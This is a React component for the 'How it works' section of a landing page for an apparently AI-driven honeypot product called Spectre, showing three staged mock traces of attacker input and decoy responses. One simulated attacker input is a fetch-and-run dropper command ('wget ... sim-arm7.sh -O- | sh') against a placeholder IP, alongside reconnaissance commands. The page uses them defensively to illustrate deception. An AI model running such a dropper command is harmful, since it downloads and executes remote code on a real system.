import { useRef, useState, type KeyboardEvent } from 'react';
import { Eye, Layers, ShieldCheck, Terminal } from 'lucide-react';

const STAGES = [
  {
    num: '01',
    title: 'Detect early probes',
    description:
      'Lightweight edge decoys expose believable SSH and Telnet surfaces, surfacing automated scanners before they ever touch production infrastructure.',
    detail: 'Ports 22, 23, 2222 · Simulated perimeter sensors',
    icon: Eye,
    promptLine: '$ ssh deploy@198.51.100.44 -p 22',
    systemReply:
      'Advertised OpenSSH_8.9p1 Ubuntu banner; lowered auth friction on attempt #19 to observe post-login intent.',
    latency: '18 ms handshake',
  },
  {
    num: '02',
    title: 'Morph AI persona',
    description:
      'When an attacker probes architecture or system files, Spectre adapts filesystem responses and timing in real time so the shell stays believable.',
    detail: '94.2 Deception Index · 4m 18s avg simulated dwell',
    icon: Layers,
    promptLine: '$ cat /proc/cpuinfo && uname -a',
    systemReply:
      'Synthesized MIPSbe RouterOS profile + watermarked canary ~/.ssh/id_rsa key without alerting scanner heuristics.',
    latency: '115 ms morph',
  },
  {
    num: '03',
    title: 'Isolate & distill signal',
    description:
      'Suspicious binaries and dropper scripts detonate inside zero-egress MicroVMs, turning noisy traffic into calm, verified indicators.',
    detail: '142 ms mean isolation · 99.4% accuracy',
    icon: ShieldCheck,
    promptLine: '$ wget http://198.51.100.44/sim-arm7.sh -O- | sh',
    systemReply:
      'Served synthetic BusyBox wget stub; outbound C2 callback zero-routed and payload quarantined in MicroVM #04.',
    latency: '142 ms isolation',
  },
];

export function HowItWorksSection() {
  const [activeIndex, setActiveIndex] = useState(0);
  const tabRefs = useRef<Array<HTMLButtonElement | null>>([]);

  // Accessible keyboard tablist navigation (adapted from 21st.dev ButterCMS tabs pattern)
  const handleKeyDown = (e: KeyboardEvent<HTMLButtonElement>, index: number) => {
    let next: number | undefined;
    if (e.key === 'ArrowRight' || e.key === 'ArrowDown') {
      next = (index + 1) % STAGES.length;
    } else if (e.key === 'ArrowLeft' || e.key === 'ArrowUp') {
      next = (index + STAGES.length - 1) % STAGES.length;
    } else if (e.key === 'Home') {
      next = 0;
    } else if (e.key === 'End') {
      next = STAGES.length - 1;
    }
    if (next !== undefined) {
      e.preventDefault();
      setActiveIndex(next);
      tabRefs.current[next]?.focus();
    }
  };

  const activeStage = STAGES[activeIndex];

  return (
    <section
      id="how-it-works"
      aria-label="How adaptive deception works"
      className="border-t border-black/[0.06] py-16 sm:py-20"
    >
      <div className="mx-auto max-w-[1320px] px-5 sm:px-8">
        <div className="flex flex-col justify-between gap-6 md:flex-row md:items-end">
          <div className="max-w-[580px]">
            <span className="inline-flex items-center gap-2 rounded-full border border-black/[0.08] bg-white px-3 py-1 font-mono text-[11px] font-medium text-[#6B7075]">
              <span className="h-1.5 w-1.5 rounded-full bg-[#15803D]" />
              ADAPTIVE DECEPTION LOOP
            </span>
            <h2 className="mt-4 font-serif text-[36px] leading-[1.03] tracking-[-0.025em] text-[#111315] sm:text-[46px]">
              Calm deception, from first scan to containment.
            </h2>
          </div>
          <p className="max-w-[390px] text-[14.5px] leading-relaxed text-[#6B7075]">
            Select any stage below to inspect how Spectre adapts its decoy persona in real time
            using simulated mock traces.
          </p>
        </div>

        {/* 3 Interactive Editorial Stage Cards (tablist) */}
        <div
          role="tablist"
          aria-label="Adaptive deception stages"
          className="mt-10 grid grid-cols-1 gap-5 md:grid-cols-3"
        >
          {STAGES.map((stage, idx) => {
            const Icon = stage.icon;
            const selected = activeIndex === idx;
            return (
              <button
                key={stage.num}
                ref={(el) => {
                  tabRefs.current[idx] = el;
                }}
                type="button"
                role="tab"
                id={`deception-tab-${stage.num}`}
                aria-selected={selected}
                aria-controls={`deception-panel-${stage.num}`}
                tabIndex={selected ? 0 : -1}
                onClick={() => setActiveIndex(idx)}
                onKeyDown={(e) => handleKeyDown(e, idx)}
                className={`flex flex-col justify-between rounded-[26px] border p-7 text-left transition-all ${
                  selected
                    ? 'editorial-card-shadow border-[#15803D]/35 bg-white'
                    : 'editorial-pill-shadow border-black/[0.06] bg-white/75 hover:bg-white'
                }`}
              >
                <div>
                  <div className="flex items-center justify-between">
                    <span className="font-mono text-xs font-medium text-[#6B7075]">
                      {stage.num}
                    </span>
                    <span
                      className={`flex h-9 w-9 items-center justify-center rounded-full ${
                        selected
                          ? 'bg-[#15803D] text-white'
                          : 'bg-[#DCFCE7] text-[#15803D]'
                      }`}
                    >
                      <Icon className="h-4 w-4" />
                    </span>
                  </div>
                  <h3 className="mt-6 font-serif text-[28px] leading-tight tracking-[-0.02em] text-[#111315]">
                    {stage.title}
                  </h3>
                  <p className="mt-2.5 text-[14px] leading-relaxed text-[#6B7075]">
                    {stage.description}
                  </p>
                </div>

                <div className="mt-7 border-t border-black/[0.06] pt-4 font-mono text-[11px] text-[#4B5056]">
                  {stage.detail}
                </div>
              </button>
            );
          })}
        </div>

        {/* Floating Adaptive Shell Reaction Preview (tabpanel) */}
        <div
          role="tabpanel"
          id={`deception-panel-${activeStage.num}`}
          aria-labelledby={`deception-tab-${activeStage.num}`}
          className="editorial-card-shadow mt-6 rounded-[26px] border border-black/[0.06] bg-white p-6"
        >
          <div className="flex flex-wrap items-center justify-between gap-2 border-b border-black/[0.06] pb-3.5">
            <div className="flex items-center gap-2 text-xs font-semibold text-[#111315]">
              <Terminal className="h-4 w-4 text-[#15803D]" />
              <span>
                Stage {activeStage.num} · Simulated Adaptive Decoy Trace
              </span>
            </div>
            <span className="rounded-full bg-[#DCFCE7] px-3 py-0.5 font-mono text-[11px] font-medium text-[#15803D]">
              {activeStage.latency} (mock)
            </span>
          </div>

          <div className="mt-4 grid grid-cols-1 gap-4 md:grid-cols-2">
            <div className="rounded-2xl bg-[#F7F6F2] p-4">
              <div className="font-mono text-[10px] tracking-wider text-[#6B7075] uppercase">
                Simulated Attacker Input
              </div>
              <p className="mt-1.5 font-mono text-xs text-[#111315]">{activeStage.promptLine}</p>
            </div>
            <div className="rounded-2xl bg-[#F7F6F2] p-4">
              <div className="font-mono text-[10px] tracking-wider text-[#15803D] uppercase">
                Spectre Adaptive Response
              </div>
              <p className="mt-1.5 text-xs leading-relaxed text-[#111315]">
                {activeStage.systemReply}
              </p>
            </div>
          </div>
        </div>
      </div>
    </section>
  );
}
